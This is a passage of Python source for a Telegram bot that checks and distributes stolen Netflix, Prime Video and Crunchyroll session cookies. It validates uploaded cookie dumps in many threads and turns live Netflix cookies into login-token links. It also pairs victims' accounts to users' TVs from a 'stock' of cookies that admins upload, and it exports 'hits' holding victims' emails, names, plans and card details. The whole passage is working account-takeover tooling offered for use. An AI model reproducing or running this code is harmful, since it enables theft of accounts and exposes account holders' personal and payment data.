        "1️⃣ Open <b>Netflix</b> on your TV\n"
        "2️⃣ Go to <b>Sign In</b> → <b>Use a Sign-In Code</b>\n"
        "3️⃣ Choose your plan below\n"
        "4️⃣ Send the code here — bot auto-activates 🚀"
        "</blockquote>",
        reply_markup=plan_inline("tvplan"),
    )


def deliver_login(chat_id, user_id, plan_key: str, username: str = ""):
    msg_id = send_message(
        chat_id,
        f"⏳ <b>FETCHING {plan_key.upper()}</b>\n"
        "<blockquote>🔍 Verifying live cookie\n⚡ Generating nftoken\n💎 Almost ready</blockquote>",
    )
    taken = take_from_store(plan_key, need_token=True)
    if not taken:
        edit_message(
            chat_id, msg_id,
            f"❌ <b>NO LIVE {plan_key.upper()} STOCK</b>\n"
            "<blockquote>Admin needs to upload fresh cookies first\nTry a different plan or check back later</blockquote>",
            reply_markup=kb([[ibtn("◀️ Main Menu", "menu:main", style="primary")]]),
        )
        return
    res = taken["check"]
    jar = cookies_to_dict(res.get("cookies") or [])
    nid = res.get("netflix_id") or jar.get("NetflixId")
    sec = jar.get("SecureNetflixId")
    res["netflix_id"] = nid

    tok = res.get("token")
    if not tok and nid:
        for _ in range(3):
            tok = generate_nftoken(nid, secure_id=sec, extra_cookies=jar)
            if tok:
                break
            time.sleep(0.7)
    if tok:
        links = build_nftoken_links(tok)
        res["token"] = tok
        res["login_pc"] = links["pc"]
        res["login_mobile"] = links["mobile"]
        res["login_tv"] = links["tv"]
        res["login_home"] = links.get("home")

    if not is_admin(user_id):
        inc_user_daily(user_id)

    card = format_account_card(res)
    markup = None
    long_links = False
    if res.get("login_pc"):
        def _u(u):
            u = u or ""
            if not u.startswith("http"):
                return None
            if len(u) > 1800:
                return "LONG"
            return u
        rows = []
        pc = _u(res.get("login_pc"))
        mob_web = _u(res.get("login_mobile_web") or res.get("mobile_web"))
        if pc and pc != "LONG":
            rows.append([ibtn("🖥  PC Login  →  Open in Browser", url=pc, style="primary")])
        if mob_web and mob_web != "LONG":
            rows.append([ibtn("📱  Mobile Web Login", url=mob_web, style="primary")])
        if pc == "LONG" or mob_web == "LONG":
            long_links = True
        if rows:
            rows.append([ibtn("◀️ Main Menu", "menu:main", style="primary")])
            markup = {"inline_keyboard": rows}
        else:
            markup = kb([[ibtn("◀️ Main Menu", "menu:main", style="primary")]])
    else:
        card += "\n\n<blockquote>⚠️ nftoken generation failed — cookie is still valid\nTry Get Login again or switch to TV Login</blockquote>"
        markup = kb([[ibtn("◀️ Main Menu", "menu:main", style="primary")]])

    ok = edit_message(chat_id, msg_id, card, reply_markup=markup)
    if not ok:
        send_message(chat_id, card, reply_markup=markup)

    log_action(username=username, user_id=user_id, command="get",
               email=res.get("email", ""), plan=res.get("plan", ""))

    if long_links or (res.get("login_pc") and not markup):
        send_message(
            chat_id,
            "🔗 <b>LOGIN LINKS</b>\n"
            f"<blockquote>━━━━━━━━━━━━━━━━━━━━</blockquote>\n"
            f"🖥 <b>PC Login</b>\n<a href=\"{res.get('login_pc')}\">→ Open PC Login</a>\n\n"
            f"📱 <b>Mobile Web</b>\n<a href=\"{res.get('login_mobile_web') or res.get('login_mobile')}\">→ Open Mobile Login</a>\n\n"
            "<blockquote>📺 For TV login use the 📺 TV Login button in main menu</blockquote>",
        )

    if res.get("login_pc"):
        body = (
            f"{'═'*28}\n"
            f"email: {res.get('email')}\n"
            f"plan: {res.get('plan')}\n"
            f"country: {res.get('country')}\n"
            f"name: {res.get('name')}\n"
            f"price: {res.get('price')}\n"
            f"payment: {res.get('pay_type') or res.get('card_brand')}\n"
            f"{'═'*28}\n\n"
            f"pc:\n{res.get('login_pc')}\n\n"
            f"mobile_app_intent:\n{res.get('login_mobile')}\n\n"
            f"mobile_web:\n{res.get('login_mobile_web') or ''}\n\n"
            f"(tv: use tv login in bot)\n"
        )
        send_document(chat_id, safe_encode(body), f"login_{plan_key}.txt",
                      "🔗 full login links\n<blockquote>⚠️ links expire in ~2 hours — open soon</blockquote>")
    elif nid:
        send_message(
            chat_id,
            f"⚠️ <b>TOKEN GENERATION FAILED</b>\n"
            f"<blockquote>📧 Account: <code>{res.get('email')}</code>\n"
            f"Cookie is still valid — try Get Login again to retry</blockquote>",
        )

    request_proof(chat_id, user_id, "netflix_login", {
        "email": res.get("email"), "plan": res.get("plan"),
        "country": res.get("country"), "expires": "~2 hours",
    }, username=username)


def start_tv_wait(chat_id, user_id, plan_key: str):
    taken = take_from_store(plan_key, need_token=False)
    if not taken:
        send_message(chat_id, f"❌ No live <b>{plan_key}</b> in store.",
                     reply_markup=main_menu_inline(user_id))
        return
    with state_lock:
        pending_state[user_id] = {
            "mode": "tv_code",
            "plan": plan_key,
            "cookies": taken["check"]["cookies"],
            "entry_id": taken["entry"].get("id"),
            "email": taken["check"].get("email"),
        }
    if not is_admin(user_id):
        inc_user_daily(user_id)
    send_message(
        chat_id,
        f"📺 <b>PLAN RESERVED</b>\n"
        f"<blockquote>"
        f"👑 Plan: <b>{plan_key.upper()}</b>\n"
        f"📧 Account: <code>{taken['check'].get('email')}</code>\n"
        f"📟 Now send the <b>TV code</b> shown at netflix.com/tv2 on your TV"
        f"</blockquote>",
        reply_markup=kb([[ibtn("❌ Cancel TV Login", "cancel_tv", style="danger")]]),
    )


def handle_tv_code(chat_id, user_id, code: str, username: str = ""):
    with state_lock:
        st = pending_state.get(user_id)
    if not st or st.get("mode") != "tv_code":
        send_message(chat_id, "No TV session. Use 📺 TV Login.",
                     reply_markup=main_menu_inline(user_id))
        return
    mid = send_message(chat_id, "⏳ Activating TV code…")
    tv = activate_tv_code(st["cookies"], code)
    with state_lock:
        pending_state.pop(user_id, None)
    if tv.get("ok"):
        card = format_tv_success(tv)
        edit_message(
            chat_id, mid, card,
            reply_markup=kb([[ibtn("◀️ Main Menu", "menu:main", style="primary")]]),
        )
        log_action(username=username, user_id=user_id, command="tv_login",
                   email=st.get("email", ""), plan=tv.get("plan") or st.get("plan", ""),
                   extra=f"code {tv.get('code')} · {tv.get('device')}")
        request_proof(chat_id, user_id, "netflix_tv", {
            "email": st.get("email"),
            "plan": tv.get("plan") or st.get("plan"),
            "country": "—",
            "expires": "tv session",
            "code": tv.get("code"),
            "device": tv.get("device"),
        }, timeout_sec=TV_PROOF_TIMEOUT_SEC, username=username)
    else:
        edit_message(chat_id, mid, f"❌ {tv.get('message') or 'tv failed'}",
                     reply_markup=kb([[ibtn("◀️ Main Menu", "menu:main", style="primary")]]))


# ── Prime TV handlers ──────────────────────────────────────────────────────
def start_prime_tv_wait(chat_id, user_id):
    taken = take_prime_from_store()
    if not taken:
        send_message(chat_id, "❌ No live <b>Prime</b> in stock.",
                     reply_markup=main_menu_inline(user_id))
        return
    with state_lock:
        pending_state[user_id] = {
            "mode": "prime_tv_code",
            "cookies": taken["cookies"],
            "info": taken.get("info") or {},
            "label": taken["entry"].get("label"),
        }
    send_message(
        chat_id,
        "📺 <b>PRIME RESERVED</b>\n"
        "<blockquote>"
        "1️⃣ Open <b>Prime Video</b> on TV\n"
        "2️⃣ Choose <b>Register on this device</b>\n"
        "3️⃣ Send the <b>6-character code</b> here"
        "</blockquote>",
        reply_markup=kb([[ibtn("❌ Cancel TV Login", "cancel_tv", style="danger")]]),
    )


def handle_prime_tv_code(chat_id, user_id, code: str, username: str = ""):
    with state_lock:
        st = pending_state.get(user_id) or {}
    if st.get("mode") != "prime_tv_code":
        send_message(chat_id, "No Prime TV session. Use Prime TV Login.",
                     reply_markup=main_menu_inline(user_id))
        return
    mid = send_message(chat_id, "⏳ Pairing Prime TV code…")
    res = pair_prime_smart_tv(st["cookies"], code)
    with state_lock:
        pending_state.pop(user_id, None)
    if res.get("success"):
        device = res.get("device") or "Smart TV"
        clean_code = re.sub(r"[^A-Za-z0-9]", "", code).upper()
        mins = max(1, TV_PROOF_TIMEOUT_SEC // 60)
        edit_message(
            chat_id, mid,
            "✅ <b>Prime TV activated!</b>\n"
            f"📺 <b>Code:</b> <code>{clean_code}</code>\n"
            "📦 Prime Video\n"
            f"📱 <b>Device:</b> {device}\n"
            f"📸 Send a screenshot within {mins} min or you'll be auto-banned.",
            reply_markup=kb([[ibtn("◀️ Main Menu", "menu:main", style="primary")]]),
        )
        log_action(username=username, user_id=user_id, command="prime_tv_login",
                   plan="Prime Video", extra=f"code {clean_code} · {device}")
        request_proof(chat_id, user_id, "prime_tv", {
            "email": "—", "plan": "Prime Video", "country": "—",
            "expires": "tv session", "code": clean_code, "device": device,
        }, timeout_sec=TV_PROOF_TIMEOUT_SEC, username=username)
    else:
        edit_message(chat_id, mid, f"❌ {res.get('error') or 'prime tv failed'}",
                     reply_markup=kb([[ibtn("◀️ Main Menu", "menu:main", style="primary")]]))


# ── Crunchyroll TV handlers ────────────────────────────────────────────────
def start_cr_tv_wait(chat_id, user_id):
    taken = take_cr_from_store()
    if not taken:
        send_message(chat_id, "❌ No live <b>Crunchyroll</b> in stock.",
                     reply_markup=main_menu_inline(user_id))
        return
    with state_lock:
        pending_state[user_id] = {
            "mode": "cr_tv_code",
            "cookies": taken["cookies"],
            "info": taken.get("info") or {},
            "label": taken["entry"].get("label"),
        }
    send_message(
        chat_id,
        "🍥 <b>CRUNCHYROLL RESERVED</b>\n"
        "<blockquote>"
        "1️⃣ Open <b>Crunchyroll</b> on your TV\n"
        "2️⃣ Choose <b>Sign in on TV</b> → get code\n"
        "3️⃣ Send the code here — bot auto-activates"
        "</blockquote>",
        reply_markup=kb([[ibtn("❌ Cancel TV Login", "cancel_tv", style="danger")]]),
    )


def handle_cr_tv_code(chat_id, user_id, code: str, username: str = ""):
    with state_lock:
        st = pending_state.get(user_id) or {}
    if st.get("mode") != "cr_tv_code":
        send_message(chat_id, "No Crunchyroll TV session. Use 🍥 Crunchyroll TV.",
                     reply_markup=main_menu_inline(user_id))
        return
    mid = send_message(chat_id, "⏳ Activating Crunchyroll TV code…")
    res = activate_cr_tv_code(st["cookies"], code)
    with state_lock:
        pending_state.pop(user_id, None)
    if res.get("ok"):
        card = format_cr_tv_success(res)
        edit_message(
            chat_id, mid, card,
            reply_markup=kb([[ibtn("◀️ Main Menu", "menu:main", style="primary")]]),
        )
        log_action(username=username, user_id=user_id, command="cr_tv_login",
                   plan=res.get("plan") or "Crunchyroll",
                   extra=f"code {res.get('code')} · {res.get('device')}")
        request_proof(chat_id, user_id, "crunchyroll_tv", {
            "email": "—",
            "plan": res.get("plan") or "Crunchyroll",
            "country": "—",
            "expires": "tv session",
            "code": res.get("code"),
            "device": res.get("device"),
        }, timeout_sec=TV_PROOF_TIMEOUT_SEC, username=username)
    else:
        edit_message(chat_id, mid, f"❌ {res.get('message') or 'crunchyroll tv failed'}",
                     reply_markup=kb([[ibtn("◀️ Main Menu", "menu:main", style="primary")]]))


def handle_admin_panel(chat_id, user_id):
    if not is_admin(user_id):
        send_message(chat_id, "⛔ Admin only.")
        return
    users_count = len(_load(USERS_FILE, {}))
    profiles = load_profiles()
    premium_users = sum(1 for p in profiles.values() if p.get("premium"))
    send_message(
        chat_id,
        "🛠 <b>ADMIN PANEL</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        + store_stats() + "\n\n"
        + prime_stats() + "\n\n"
        + cr_stats() + "\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"<blockquote>👥 Total users: <b>{users_count}</b>\n"
        f"⭐ Premium users: <b>{premium_users}</b></blockquote>\n\n"
        "<blockquote>"
        "/addpremium &lt;uid&gt; — activate premium\n"
        "/rmpremium &lt;uid&gt; — remove premium\n"
        "/addchecks &lt;uid&gt; &lt;n&gt; — add checks\n"
        "/unban &lt;uid&gt; — unban user"
        "</blockquote>",
        reply_markup=admin_menu_inline(),
    )


def handle_admin_upload_prompt(chat_id, user_id):
    if not is_admin(user_id):
        return
    with state_lock:
        pending_state[user_id] = {"mode": "admin_upload"}
    send_message(chat_id, "📤 Send ZIP/TXT of Netflix cookies to add to <b>stock store</b>.",
                 reply_markup=kb([[ibtn("❌ Cancel", "cancel_action", style="danger")]]))


def handle_prime_upload_prompt(chat_id, user_id):
    if not is_admin(user_id):
        return
    with state_lock:
        pending_state[user_id] = {"mode": "admin_upload_prime"}
    send_message(chat_id, "📤 Send ZIP/TXT of Amazon cookies to add to <b>Prime stock</b>.",
                 reply_markup=kb([[ibtn("❌ Cancel", "cancel_action", style="danger")]]))


def handle_cr_upload_prompt(chat_id, user_id):
    if not is_admin(user_id):
        return
    with state_lock:
        pending_state[user_id] = {"mode": "admin_upload_cr"}
    send_message(chat_id, "📤 Send ZIP/TXT of Crunchyroll cookies to add to <b>Crunchyroll stock</b>.",
                 reply_markup=kb([[ibtn("❌ Cancel", "cancel_action", style="danger")]]))


def handle_clear_store(chat_id, user_id):
    if not is_admin(user_id):
        return
    save_store({"premium": [], "standard": [], "basic": [], "mobile": [], "other": []})
    send_message(chat_id, "🧹 Netflix store cleared.", reply_markup=admin_menu_inline())


def handle_prime_clear(chat_id, user_id):
    if not is_admin(user_id):
        return
    save_prime_store([])
    send_message(chat_id, "🧹 Prime store cleared.", reply_markup=admin_menu_inline())


def handle_cr_clear(chat_id, user_id):
    if not is_admin(user_id):
        return
    save_cr_store([])
    send_message(chat_id, "🧹 Crunchyroll store cleared.", reply_markup=admin_menu_inline())


def admin_upload_prime(chat_id, user_id, raw: bytes, fname: str):
    try:
        text = raw.decode("utf-8", errors="replace")
    except Exception:
        text = ""
    accounts = extract_prime_accounts_from_text(text, fname)
    if not accounts:
        send_message(chat_id, "❌ No Prime accounts found in file.")
        return
    store = load_prime_store()
    store.extend([{"raw": a["raw"], "label": a.get("label")} for a in accounts])
    save_prime_store(store)
    send_message(chat_id, f"✅ Added <b>{len(accounts)}</b> Prime account(s) to stock.")


def admin_upload_cr(chat_id, user_id, raw: bytes, fname: str):
    try:
        text = raw.decode("utf-8", errors="replace")
    except Exception:
        text = ""
    accounts = extract_cr_accounts_from_text(text, fname)
    if not accounts:
        send_message(chat_id, "❌ No Crunchyroll accounts found in file.")
        return
    store = load_cr_store()
    store.extend([{"raw": a["raw"], "label": a.get("label")} for a in accounts])
    save_cr_store(store)
    send_message(chat_id, f"✅ Added <b>{len(accounts)}</b> Crunchyroll account(s) to stock.")


# ═══════════════════ JOBS ═══════════════════
def run_purify_job(chat_id, user_id, job_id, file_bytes, fname):
    if not deduct_check(user_id, 1):
        send_message(
            chat_id,
            "❌ <b>OUT OF CHECKS</b>\n"
            "<blockquote>You have 0 checks left.\nRefer friends to earn more, or upgrade to ⭐ Premium.</blockquote>",
            reply_markup=main_menu_inline(user_id),
        )
        return
    items = load_cookies_from_upload(file_bytes, fname)
    if not items:
        send_message(chat_id, "❌ No valid cookies found in that file.", reply_markup=main_menu_inline(user_id))
        return
    total = len(items)
    mid = send_message(chat_id, f"✨ <b>Purifying...</b> <code>0/{total}</code>")
    working = []
    start_t = time.time()
    for i, (label, cookies) in enumerate(items):
        if not job_alive(user_id, job_id):
            if mid:
                edit_message(chat_id, mid, "🛑 <b>Cancelled.</b>", reply_markup=main_menu_inline(user_id))
            return
        res = check_one_cookie(cookies, label, need_token=False)
        if res["status"] == "working":
            working.append((label, cookies, res))
        if mid and (i + 1) % 5 == 0:
            pct = int(100 * (i + 1) / total)
            edit_message(chat_id, mid, f"✨ <b>Purifying...</b> <code>{i+1}/{total}</code> ({pct}%)")
    elapsed = int(time.time() - start_t)
    if not job_alive(user_id, job_id):
        if mid:
            edit_message(chat_id, mid, "🛑 <b>Cancelled.</b>", reply_markup=main_menu_inline(user_id))
        return
    if not working:
        edit_message(chat_id, mid, f"✨ <b>Purify done</b> — 0 working hits out of {total} 😕",
                     reply_markup=kb([[ibtn("◀️ Main Menu", "menu:main", style="primary")]]))
        return
    buf = io.StringIO()
    for label, cookies, res in working:
        buf.write(f"# {strip_surrogates(label)}\n")
        buf.write(f"Email: {strip_surrogates(res.get('email','?'))}\n")
        buf.write(f"Plan: {res.get('plan','?')}\n")
        buf.write(f"Country: {res.get('country','?')}\n")
        buf.write(f"Cookie: {cookies_to_header(cookies)}\n\n")
    out_bytes = safe_encode(buf.getvalue())
    edit_message(
        chat_id, mid,
        "✨ <b>PURIFY DONE</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "<blockquote>"
        f"📦 Checked: <b>{total}</b>\n"
        f"✅ Working: <b>{len(working)}</b>\n"
        f"❌ Dead: <b>{total - len(working)}</b>\n"
        f"⏱ Time: <b>{elapsed}s</b>"
        "</blockquote>",
        reply_markup=kb([[ibtn("◀️ Main Menu", "menu:main", style="primary")]]),
    )
    send_document(chat_id, out_bytes, f"purified_{len(working)}.txt", caption="✨ Clean cookies — working only")


def run_split_job(chat_id, user_id, job_id, file_bytes, fname):
    if not deduct_check(user_id, 1):
        send_message(
            chat_id,
            "❌ <b>OUT OF CHECKS</b>\n"
            "<blockquote>You have 0 checks left.\nRefer friends to earn more, or upgrade to ⭐ Premium.</blockquote>",
            reply_markup=main_menu_inline(user_id),
        )
        return
    items = load_cookies_from_upload(file_bytes, fname)
    if not items:
        send_message(chat_id, "❌ No valid cookies found.", reply_markup=main_menu_inline(user_id))
        return
    total = len(items)
    mid = send_message(chat_id, f"✂️ <b>Splitting...</b> <code>0/{total}</code>")
    by_plan: Dict[str, list] = {}
    start_t = time.time()
    for i, (label, cookies) in enumerate(items):
        if not job_alive(user_id, job_id):
            if mid:
                edit_message(chat_id, mid, "🛑 <b>Cancelled.</b>", reply_markup=main_menu_inline(user_id))
            return
        res = check_one_cookie(cookies, label, need_token=False)
        if res["status"] == "working":
            pk = res.get("plan_key") or "other"
            by_plan.setdefault(pk, []).append((label, cookies, res))
        if mid and (i + 1) % 5 == 0:
            pct = int(100 * (i + 1) / total)
            edit_message(chat_id, mid, f"✂️ <b>Splitting...</b> <code>{i+1}/{total}</code> ({pct}%)")
    elapsed = int(time.time() - start_t)
    if not job_alive(user_id, job_id):
        if mid:
            edit_message(chat_id, mid, "🛑 <b>Cancelled.</b>", reply_markup=main_menu_inline(user_id))
        return
    total_working = sum(len(v) for v in by_plan.values())
    edit_message(
        chat_id, mid,
        "✂️ <b>SPLIT DONE</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "<blockquote>"
        f"📦 Checked: <b>{total}</b>\n"
        f"✅ Working: <b>{total_working}</b>\n"
        f"📂 Plans: <b>{len(by_plan)}</b>\n"
        f"⏱ Time: <b>{elapsed}s</b>"
        "</blockquote>\n"
        "Sending plan files below 👇",
        reply_markup=kb([[ibtn("◀️ Main Menu", "menu:main", style="primary")]]),
    )
    if not by_plan:
        return
    zip_buf = io.BytesIO()
    with zipfile.ZipFile(zip_buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for pk, entries in by_plan.items():
            buf = io.StringIO()
            for label, cookies, res in entries:
                buf.write(f"# {strip_surrogates(label)}\n")
                buf.write(f"Email: {strip_surrogates(res.get('email','?'))}\n")
                buf.write(f"Plan: {res.get('plan','?')}\n")
                buf.write(f"Country: {res.get('country','?')}\n")
                buf.write(f"Cookie: {cookies_to_header(cookies)}\n\n")
            zf.writestr(f"{pk}.txt", safe_encode(buf.getvalue()))
    zip_buf.seek(0)
    send_document(
        chat_id, zip_buf.read(), f"split_{total_working}.zip",
        caption=f"✂️ Split result — {total_working} hits across {len(by_plan)} plan(s)",
    )


def run_check_job(chat_id, user_id, job_id, file_bytes, fname, status_mid, to_store: bool = False):
    items = load_cookies_from_upload(file_bytes, fname)
    if not items:
        edit_message(chat_id, status_mid, "❌ No valid cookies found.",
                     reply_markup=main_menu_inline(user_id))
        return
    total = len(items)
    edit_message(
        chat_id, status_mid,
        f"✅ <b>Loaded</b> <code>{total}</code>\n<blockquote>🚀 {MAX_THREADS} threads…</blockquote>",
        reply_markup=kb([[ibtn("🔥 Live Hits", "live_hits", style="primary")]]),
    )

    start_t = time.time()
    counters = {"done": 0, "working": 0, "expired": 0, "errors": 0}
    current_label = {"v": items[0][0]}
    working_results = []
    seen_fp = set()
    lock = Lock()
    last_edit = {"t": 0.0}
    stop = threading.Event()

    def worker(label, cookies):
        if not job_alive(user_id, job_id):
            return
        current_label["v"] = label
        res = check_one_cookie(cookies, label, need_token=False)
        with lock:
            counters["done"] += 1
            if res["status"] == "working":
                fp = cookie_fingerprint(cookies)
                if fp and fp in seen_fp:
                    counters["expired"] += 1
                else:
                    if fp:
                        seen_fp.add(fp)
                    counters["working"] += 1
                    working_results.append(res)
                    with hits_lock:
                        live_hits.setdefault(user_id, []).append({
                            "email": res.get("email"), "plan": res.get("plan"),
                            "country": res.get("country"),
                            "extra_members": res.get("extra_members"),
                        })
            elif res["status"] == "expired":
                counters["expired"] += 1
            else:
                counters["errors"] += 1

    def progress_loop():
        while not stop.is_set():
            now = time.time()
            if now - last_edit["t"] >= 1.0:
                last_edit["t"] = now
                edit_message(
                    chat_id, status_mid,
                    format_progress(counters["done"], total, counters["working"],
                                    counters["expired"], counters["errors"],
                                    current_label["v"], now - start_t),
                    reply_markup=kb([[ibtn("🔥 Live Hits", "live_hits", style="primary")]]),
                )
            time.sleep(1.0)

    threading.Thread(target=progress_loop, daemon=True).start()
    with ThreadPoolExecutor(max_workers=MAX_THREADS) as ex:
        futs = [ex.submit(worker, lab, cks) for lab, cks in items]
        for _ in as_completed(futs):
            if not job_alive(user_id, job_id):
                break
    stop.set()

    if not job_alive(user_id, job_id):
        edit_message(chat_id, status_mid, "🛑 <b>Cancelled.</b>",
                     reply_markup=main_menu_inline(user_id))
        return

    with jobs_lock:
        if user_jobs.get(user_id, {}).get("job_id") == job_id:
            user_jobs[user_id]["working_results"] = working_results

    elapsed = time.time() - start_t
    by_plan: Dict[str, List] = {}
    countries: Dict[str, int] = {}
    for h in working_results:
        pk = h.get("plan_key") or "other"
        by_plan.setdefault(pk, []).append(h)
        cc = (h.get("country") or "XX").upper()
        countries[cc] = countries.get(cc, 0) + 1
    top_c = sorted(countries.items(), key=lambda x: -x[1])[:10]
    c_lines = "\n".join(f"  <code>{c}</code>: {n}" for c, n in top_c)
    summary = (
        "✅ <b>Check complete</b>\n\n"
        "<blockquote>"
        f"📦 Total: <b>{total}</b>\n"
        f"✅ Working: <b>{counters['working']}</b>\n"
        f"❌ Expired: <b>{counters['expired']}</b>\n"
        f"⚠️ Errors: <b>{counters['errors']}</b>\n"
        f"⏱ {int(elapsed)}s"
        "</blockquote>\n\n"
        f"<blockquote>🌍 Countries:\n{c_lines or '—'}</blockquote>"
    )
    if to_store and is_admin(user_id):
        counts = store_add_working(working_results)
        summary += (
            f"\n\n<blockquote>📤 <b>stock update</b>\n"
            f"• premium: <b>{counts.get('premium',0)}</b>\n"
            f"• standard: <b>{counts.get('standard',0)}</b>\n"
            f"• basic: <b>{counts.get('basic',0)}</b>\n"
            f"• mobile: <b>{counts.get('mobile',0)}</b>\n"
            f"• other: <b>{counts.get('other',0)}</b>\n"
            f"total added: <b>{counts.get('total',0)}</b></blockquote>"
        )

    rows = [[ibtn("🔗 Generate Links (batch)", "gen_links_batch", style="primary"),
             ibtn("📄 All Hits TXT", "all_hits_txt", style="primary")]]
    for pk, lst in by_plan.items():
        rows.append([ibtn(f"📄 {pk.title()} ({len(lst)})", f"plan_txt:{pk}", style="primary")])
    rows.append([ibtn("🔥 Live Hits", "live_hits", style="primary"),
                 ibtn("◀️ Main Menu", "menu:main", style="primary")])
    edit_message(chat_id, status_mid, summary, reply_markup=kb(rows))

    if counters.get("working", 0) > 0:
        plan_summary = " | ".join(f"{pk}:{len(v)}" for pk, v in by_plan.items())
        log_action(
            username=_check_usernames.get(user_id, ""),
            user_id=user_id, command="check",
            extra=f"{counters['working']}/{total} hits · {plan_summary}",
        )

    if working_results:
        for pk, lst in by_plan.items():
            buf = io.StringIO()
            for h in lst:
                buf.write(f"Email: {strip_surrogates(h.get('email') or '')}\n")
                buf.write(f"Plan: {h.get('plan')}\nCountry: {h.get('country')}\n")
                buf.write(f"Extra: {h.get('extra_members')}\nName: {strip_surrogates(h.get('name') or '')}\nPrice: {h.get('price')}\n")
                buf.write(f"Cookie: {cookies_to_header(h['cookies'])}\n\n")
            send_document(chat_id, safe_encode(buf.getvalue()), f"hits_{pk}.txt",
                          f"📄 {pk.title()} — {len(lst)} accounts")

        zip_buf = io.BytesIO()
        with zipfile.ZipFile(zip_buf, "w", zipfile.ZIP_DEFLATED) as zf:
            for i, h in enumerate(working_results):
                safe = re.sub(r'[<>:"/\\|?*]', "_", strip_surrogates(h.get("email") or "x"))
                name = f"{i:03d}_[{h.get('country')}] [{safe}] - {h.get('plan')}.json"
                payload = list(h["cookies"]) + [{"_meta": {k: strip_surrogates(str(h.get(k))) for k in
                             ("plan", "email", "country", "extra_members", "price")}}]
                zf.writestr(name, json.dumps(payload, indent=2, ensure_ascii=False))
        zip_buf.seek(0)
        send_document(chat_id, zip_buf.read(), "working_netflix_cookies.zip",
                      f"✅ {len(working_results)} working")


def gen_links_for_results(chat_id, user_id):
    with jobs_lock:
        working = (user_jobs.get(user_id) or {}).get("working_results") or []
    if not working:
        send_message(chat_id, "No hits in last check.")
        return
    total = len(working)
    mid = send_message(chat_id, f"⏳ Generating nftoken links for <b>all {total}</b> accounts…")
    lines = []
    ok = 0
    fail = 0
    for i, h in enumerate(working, 1):
        jar = cookies_to_dict(h.get("cookies") or [])
        nid = h.get("netflix_id") or jar.get("NetflixId")
        sec = jar.get("SecureNetflixId")
        tok = generate_nftoken(nid, secure_id=sec, extra_cookies=jar) if nid else None
        if not tok:
            fail += 1
            lines.append(
                f"═══ {strip_surrogates(h.get('email') or '')} | {h.get('plan')} | {h.get('country')} ═══\n"
                f"TOKEN: FAILED\nCookie: {cookies_to_header(h.get('cookies') or [])}\n\n"
            )
            if i % 10 == 0 or i == total:
                edit_message(chat_id, mid, f"⏳ Links {i}/{total} — ok {ok} fail {fail}")
            continue
        links = build_nftoken_links(tok)
        ok += 1
        lines.append(
            f"═══ {strip_surrogates(h.get('email') or '')} | {h.get('plan')} | {h.get('country')} ═══\n"
            f"Name: {strip_surrogates(h.get('name') or '—')}\n"
            f"Price: {h.get('price') or '—'}\n"
            f"Extra: {h.get('extra_members')}\n"
            f"PC: {links['pc']}\n"
            f"Mobile: {links['mobile']}\n"
            f"Cookie: {cookies_to_header(h.get('cookies') or [])}\n\n"
        )
        markup = {
            "inline_keyboard": [
                [ibtn("🖥 PC Login", url=links["pc"][:2000], style="primary")],
                [ibtn("📱 Mobile", url=(links.get("mobile_web") or links["mobile"])[:2000], style="primary")],
            ]
        }
        extra = " | Extra" if h.get("extra_members") else ""
        pay = h.get("pay_type") or h.get("card_brand") or "—"
        if h.get("card_last4"):
            pay = f"{pay} {h.get('card_last4')}"
        picon = _plan_icon(h.get("plan") or "")
        send_message(
            chat_id,
            f"✅ <b>HIT {ok}/{total}</b>\n"
            f"<blockquote>━━━━━━━━━━━━━━━━━━━━</blockquote>\n"
            f"📧 <b>Email</b>  <code>{strip_surrogates(h.get('email') or '')}</code>\n"
            f"{picon} <b>Plan</b>  <b>{h.get('plan')}</b>{extra}  ·  <code>{h.get('country')}</code>\n"
            f"👤 <b>Name</b>  {strip_surrogates(h.get('name') or '—')}  ·  💰 <b>Price</b>  {h.get('price') or '—'}\n"
            f"💳 <b>Payment</b>  {pay}  ·  🎞 <b>Quality</b>  {h.get('video_quality') or '—'}\n"
            f"<blockquote>⚡ PC · Mobile links below · Expires in ~2 hours</blockquote>",
            reply_markup=markup,
        )
        if i % 5 == 0 or i == total:
            edit_message(chat_id, mid, f"⏳ Links {i}/{total} — ok {ok} fail {fail}")
        time.sleep(0.05)

    if lines:
        send_document(
            chat_id,
            safe_encode("".join(lines)),
            "login_links_ALL.txt",
            f"🔗 All accounts: {ok} links, {fail} failed (full TXT)",
        )
        edit_message(
            chat_id, mid,
            f"✅ Done. Links for <b>{ok}</b>/{total} accounts (all posted + full TXT). Fail: {fail}",
            reply_markup=kb([[ibtn("◀️ Main Menu", "menu:main", style="primary")]]),
        )
    else:
        edit_message(chat_id, mid, "❌ Could not generate any nftokens.",
                     reply_markup=kb([[ibtn("◀️ Main Menu", "menu:main", style="primary")]]))


def send_plan_txt(chat_id, user_id, plan_key):
    with jobs_lock:
        working = (user_jobs.get(user_id) or {}).get("working_results") or []
    lst = [h for h in working if (h.get("plan_key") or "other") == plan_key]
    if not lst:
        send_message(chat_id, "No hits for that plan.")
        return
    buf = io.StringIO()
    for h in lst:
        buf.write(f"Email: {strip_surrogates(h.get('email') or '')}\nPlan: {h.get('plan')}\nCountry: {h.get('country')}\nExtra: {h.get('extra_members')}\n")
        buf.write(f"Cookie: {cookies_to_header(h['cookies'])}\n\n")
    send_document(chat_id, safe_encode(buf.getvalue()), f"hits_{plan_key}.txt", f"📄 {plan_key} — {len(lst)}")


def send_all_hits_txt(chat_id, user_id):
    with jobs_lock:
        working = (user_jobs.get(user_id) or {}).get("working_results") or []
    if not working:
        send_message(chat_id, "No hits.")
        return
    buf = io.StringIO()
    for h in working:
        buf.write(f"Email: {strip_surrogates(h.get('email') or '')}\nPlan: {h.get('plan')}\nCountry: {h.get('country')}\nExtra: {h.get('extra_members')}\n")
        buf.write(f"Cookie: {cookies_to_header(h['cookies'])}\n\n")
    send_document(chat_id, safe_encode(buf.getvalue()), "all_hits.txt", f"📄 All hits — {len(working)}")


# ═══════════════════ MESSAGE HANDLERS ═══════════════════
def handle_document(msg):
    chat_id = msg["chat"]["id"]
    user_id = msg["from"]["id"]
    username = msg.get("from", {}).get("username", "")
    doc = msg.get("document") or {}
    fname = doc.get("file_name") or "cookies.bin"
    if not any(fname.lower().endswith(ext) for ext in (".zip", ".txt", ".json", ".cookies")):
        send_message(chat_id, "Send .zip / .txt / .json")
        return

    with state_lock:
        st = pending_state.get(user_id) or {}

